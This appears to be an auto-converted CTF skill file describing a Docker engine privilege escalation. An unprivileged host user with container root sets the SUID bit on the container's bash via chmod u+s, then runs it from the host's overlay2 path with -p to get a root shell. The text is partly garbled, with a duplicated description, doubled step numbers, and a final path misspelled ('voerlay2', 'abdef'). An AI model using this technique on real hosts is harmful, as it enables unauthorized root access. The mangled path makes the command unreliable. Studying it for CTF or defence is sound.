---
id: challenge-moby-docker-engine-privesc-498e07
name: moby docker engine privesc
description: First off, find the directory which the docker container mounted Assume the directory above found, we can investigate in the directory.
category: pwn
triggers: [moby docker engine privesc, general, unknown, moby, docker, engine, privesc]
tools: [docker]
artifacts: []
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: jesusgavancho-exploit-notes-ab282b7380c0
source_type: challenge
version: 1.0.0
level: technique
depends_on: [pwn-category-overview]
references: [skill:pwn-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# moby docker engine privesc

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-exploit-notes-ab282b7380c0.json` (`TECH-4EA4CA18AEBE4473`)
**Source validation:** `imported`

## When to use

- moby docker engine privesc
- general
- Unknown

## Steps

### 1. 1. Find Docker Container Directory

First off, find the directory which the docker container mounted Assume the directory above found, we can investigate in the directory.

```bash
findmnt

# Results e.g.
/var/lib/docker/overlay2/abcdef...xyz/merged
```

### 2. 1. Find Docker Container Directory (command 2)

First off, find the directory which the docker container mounted Assume the directory above found, we can investigate in the directory.

```bash
ls -la /var/lib/docker/overlay2/abcdef...xyz/merged/
```

### 3. 2. Prepare SUID Binary in Container

If we can be root in the docker container, set uid arbitrary binary as below. Please note that we need to do that in the container, not the real host.

```bash
chmod u+s /bin/bash
```

### 4. 3. Execute the SUID Binary in Real Host

Back to the real host machine again, execute the binary which we set uid to privilege escalation. We should get a root shell.

```bash
/var/lib/docker/voerlay2/abdef...xyz/merged/bin/bash -p
```

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
